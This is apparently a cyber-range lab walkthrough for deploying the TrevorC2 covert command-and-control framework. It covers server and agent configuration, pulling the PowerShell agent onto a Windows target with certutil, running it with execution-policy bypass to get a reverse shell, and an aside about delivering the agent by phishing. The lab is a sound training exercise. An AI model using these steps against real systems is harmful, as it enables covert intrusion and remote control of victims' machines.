## **INTRODUCTION**

TrevorC2 is a client/server model for masking command and control through a normally browsable website. Detection becomes much harder as time intervals are different and do not use POST requests for data exfiltration.

There are two components to TrevorC2 - the client and the server. The client can be configured to be used with anything. In this example, it's coded in Python but can easily be ported to C#, PowerShell, or whatever you want.

Currently, the TrevorC2 client supports Windows, MacOS, and Linux. You can always byte-compile the Windows one to get an executable, but your preference would be to use Windows without having to drop an executable as a stager.

You can learn more about TrevorC2 on the project's official GitHub repository: [https://github.com/trustedsec/trevorc2/tree/master](https://github.com/trustedsec/trevorc2/tree/master)

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and ssh service for Webshell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|TrevorC2_Server|192.168.125.100|rangeadmin|password_CR1|
|Windows_Target|192.168.125.150|rangeadmin|password_CR1|

For VPN access steps see the Rules section.

##   
  
**INSTALLATION**

**NOTE: TrevorC2 has already been installed on the TrevorC2_Server system in the lab environment, this section has been added as a reference if you want to install TrevorC2 on your own system/VM.**

Installing the TrevorC2 Server is straightforward. Given that the Framework is developed in Python3, the only step that you need to perform is to install the Python3 packages and dependencies.

In this scenario, you will not be required to perform the installation yourself as the TrevorC2 server has already been installed and configured on the TrevorC2_Server system in the lab environment. You can access the TrevorCR_Server system in the lab environment via an SSH Webshell (Access instructions are outlined in the LAB ACCESS GUIDELINES section).

For the benefit of reference, we have outlined the installation steps below, in the event you want to set up TrevorC2 on your own server:

1. To begin with, you will need to clone the TrevorC2 GitHub repository onto your server or system where you want to run the TrevorC2 server, this can be done by running the following commands:
    

```
sudo apt-get update && sudo apt-get install python3 python3-pip -y

cd /opt

git clone https://github.com/trustedsec/trevorc2.git

cd trevorc2/
```

1. You will then need to install the necessary Python3 packages and dependencies, this can be done by running the following command:
    

```
pip3 install -r requirements.txt
```

1. After installing the required Python3 dependencies, you can test the efficacy of the installation by running the TrevorC2 server, this can be done by running the following command:
    

```
cd /opt/trevorc2

chmod +x trevorc2_server.py

sudo ./trevorc2_server.py
```

If all dependencies and packages were installed successfully, the TrevorC2 server should start successfully with a similar output to that shown in the code block below.

```
TrevorC2 - Legitimate Website Covert Channel
Written by: David Kennedy (@HackingDave)
https://www.trustedsec.com
[*] Cloning website: https://www.google.com
[*] Site cloned successfully.
[*] Starting Trevor C2 Server...
[*] Next, enter the command you want the victim to execute.
[*] Client uses random intervals, this may take a few.
[*] Type help for usage. Example commands, list, interact.
```

Now that you have completed the installation process and tested the TrevorC2 server, we can move on to the next step, which will involve configuring the TrevorC2 server to modify the functionality of the TrevorC2 server based on your requirements.

## **CONFIGURING THE SERVER**

Once installed, the TrevorC2 server will need to be configured based on your requirements.

The TrevorC2 server code is contained in the `trevorc2_server.py` file. The Python code has been laid out very well and has excellent documentation to aid you in the configuration of the TrevorC2 server.

You can run the TrevorC2 server with the default configuration with no issues, however, if you want to modify parameters like the website you want to clone or modify the encryption key, you will need to make modifications.

You can access the `trevorc2_server.py` file on the **TrevorC2_Server** system in the lab environment via SSH, the `trevorc2` directory is accessible under the following directory:

```
/home/rangeadmin/trevorc2
```

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/04df54de_1.png)

The modifiable parameters are specified at the top of the `trevorc2_server.py` file. As shown in the code block below, you are free to modify parameters like the URL you would like to clone, the site path query, the encryption CIPHER, and much more:

```
# CONFIG CONSTANTS:

URL = ("https://www.google.com") # URL to clone to house a legitimate website
USER_AGENT = ("User-Agent: Mozilla/5.0 (Windows NT 6.3; Trident/7.0; rv:11.0) like Gecko")

# THIS IS WHAT PATH WE WANT TO HIT FOR CODE - THIS CAN BE WHATEVER PATH YOU WANT
ROOT_PATH_QUERY = ("/")

# THIS FLAG IS WHERE THE CLIENT WILL SUBMIT VIA URL AND QUERY STRING GET PARAMETER
SITE_PATH_QUERY = ("/images")

# THIS IS THE QUERY STRING PARAMETER USED
QUERY_STRING = ("guid=")

# STUB FOR DATA - THIS IS USED TO SLIP DATA INTO THE SITE, WANT TO CHANGE THIS SO ITS NOT STATIC
STUB = ("oldcss=")

# Turn to True for SSL support
SSL = False
CERT_FILE = "" # Your Certificate for SSL

# THIS IS OUR ENCRYPTION KEY - THIS NEEDS TO BE THE SAME ON BOTH SERVER AND CLIENT FOR APPROPRIATE DECRYPTION. RECOMMEND CHANGING THIS FROM THE DEFAULT KEY
CIPHER = ("Tr3v0rC2R0x@nd1s@w350m3#TrevorForget")
```

After making your modifications to the configuration options, you can save the file and start the server to verify whether the configuration you specified is operating as expected.

In this scenario, we will be using the default configuration to provide you with a consistent experience.

## **CONFIGURING THE CLIENT**

After modifying the `trevorc2_server.py` file, you will also need to modify the TrevorC2 clients to ensure that they call back to the IP address of the TrevorC2 server.

The TrevorC2 clients are available under the trevorc2 directory:

```
cd /home/rangeadmin/trevorc2/agents/
```

In the `/home/rangeadmin/trevorc2/agents` directory, you will be provided with clients written in different languages designed for different/specific operating systems. For this demonstration, we will be utilizing the PowerShell agent for initial access and post-exploitation on the Windows_Target system in the lab.

To begin with, you will need to modify the `trevorc2_client.ps1` file, this can be done through the use of the nano or VIM text editor:

```
vim trevorc2_client.ps1
```

Similar to the `trevorc2_server.py` file, the `trevorc2_client.ps1` file will have the configuration options specified at the top as shown in the image below:

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/0a66fc84_2.png)

You will need to modify the value of the $SITE_URL variable and ensure that it points to the IP address of the TrevorC2 server, in this case, we will be utilizing the TrevorC2_Server server in the lab environment to run the server, as a result, the IP address you will need to specify here is `192.168.125.100`.

After making the necessary modifications, you can transfer the `trevorc2_client.ps1` agent to the target system, either by means of an initial access attack vector like phishing or as part of a larger attack where the agent can be dropped post-compromise.

In this scenario, we will be transferring the `trevorc2_client.ps1` agent to the Windows_Target system in the lab environment via a web browser and PowerShell.

## **STARTING THE SERVER**

Once the server and client Python files are configured, you can start the server to start receiving call backs from agents.

You can start the server by running the following command:

```
sudo ./trevorc2_server.py
```

If the server starts successfully, you should see output similar to that shown in the screenshot below:

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/34c2a07e_3.png)

NOTE: Given that the lab environment is not connected to the internet, you may get an error informing you that TrevorC2 is unable to clone the default site ([www.google.com](http://www.google.com)), as a result, the server will clone a default site.

Once you have the server running, leave the window open as we need to keep the server active.

## **TRANSFERRING THE AGENT**

Now that we have the server running, we will need to transfer the `trevorc2_client.ps1` agent to the Windows_Target system. We can achieve this by setting up a simple HTTP server on the TrevorC2_Server system with Python to host the agent and then download it.

Open a new SSH session on the TrevorC2_Server system and navigate to the following directory:

```
cd /home/rangeadmin/trevorc2/agents
```

Setup an HTTP server on port 8000 with Python3 by running the following command:

```
sudo python3 -m http.server 8000
```

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/df3fe3ed_4.png)

We can now open an RDP session on the Windows_Target system and download the agent hosted on the web server on the TrevorC2_Server system with PowerShell by running the following command:

```
cd Desktop

certutil -urlcache -f http://192.168.125.100:8000/trevorc2_client.ps1 client.ps1
```

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/5dff7f07_5.png)

After successfully transferring the agent to the Windows_Target system, we can now move on to the next step, which will involve executing the client to get a callback on the server.

## **GETTING A SHELL**

The next step will involve executing the PowerShell agent we have transferred to the Windows_Target system, this can be done by running the following command:

```
powershell -ep bypass

.\client.ps1
```

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/a0760b19_6.png)

After executing the agent, you should have received a call back on the TrevorC2 server, you can switch back to the SSH session where you had left the server running and you should see output similar to that shown in the image below:

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/79ad3b49_7.png)

After receiving the callback, we can now interact with the target system using the TrevorC2 server command line interface, the first step will involve listing the active agents, this can be done by running the following command:

```
list
```

As shown in the screenshot below, the preceding command will provide you with a list of active agents and their respective identifiers, hostnames, and IP addresses.

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/78c9daf4_8.png)

Given that we only have one agent, we can interact with the agent by running the following command:

```
interact <id>
```

As shown in the screenshot below, interacting with the Windows agent will provide you with a reverse shell on the Windows_Target system consequently allowing you to remotely execute Windows commands on the target system.

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/4527f437_9.png)

Now that we have established a reverse shell, we can execute some Windows commands to verify the status of the C2 communication channel between the server and client.

As shown in the following screenshot, Windows commands are executed successfully and we get the output of the commands in a few seconds.

![](https://cdn.cyberranges.com/public/user/65423ade063dc5007cd1cb24/1c7cfe81_10.png)

After running commands, you have the ability to exit the current reverse shell session by running the following command:

```
back
```

This will allow you to list out and interact with other agents (if you have any), the agents will be kept active as long as they are running on the target system regardless if the TrevorC2 server is running.

This concludes the configuration, deployment and usage of the TrevorC2 framework. Feel free to capture and analyze the traffic between the client and the server with Wireshark (Installed on the Windows_Target system) to get a better understanding of how the communication between the two is facilitated via HTTP.